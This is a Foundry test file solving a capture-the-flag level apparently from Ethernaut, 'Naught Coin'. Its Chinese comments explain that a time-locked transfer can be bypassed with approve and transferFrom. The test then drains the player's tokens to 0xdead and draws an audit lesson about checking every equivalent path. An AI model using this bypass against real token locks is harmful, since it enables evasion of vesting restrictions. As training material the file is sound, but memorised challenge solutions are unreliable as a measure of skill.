// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {NaughtCoinFactory} from "../src/levels/NaughtCoinFactory.sol";
import {NaughtCoin} from "../src/levels/NaughtCoin.sol";

// Level 15: Naught Coin
// transfer 被 override 锁 10 年，但 transferFrom 没锁——ER-C20 两条转账路只堵了一条
// 审计教训：override 加限制时，排查所有等价路径
contract Level15_NaughtCoin_Test is Test {
    address public player = makeAddr("player");
    NaughtCoinFactory public factory;
    NaughtCoin public instance;

    function setUp() public {
        factory = new NaughtCoinFactory();
        instance = NaughtCoin(factory.createInstance(player));
        assertGt(instance.balanceOf(player), 0, "player should start with tokens");
    }

    function test_Solve() public {
        // ① 授权自己当 spender（绕开被锁的 transfer）
        vm.startPrank(player);
        instance.approve(player, instance.balanceOf(player));

        // ② 走没锁的 transferFrom，全部转走
        instance.transferFrom(player, address(0xdead), instance.balanceOf(player));
        vm.stopPrank();

        assertEq(instance.balanceOf(player), 0, "tokens not drained");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 15 not cleared"
        );
    }
}
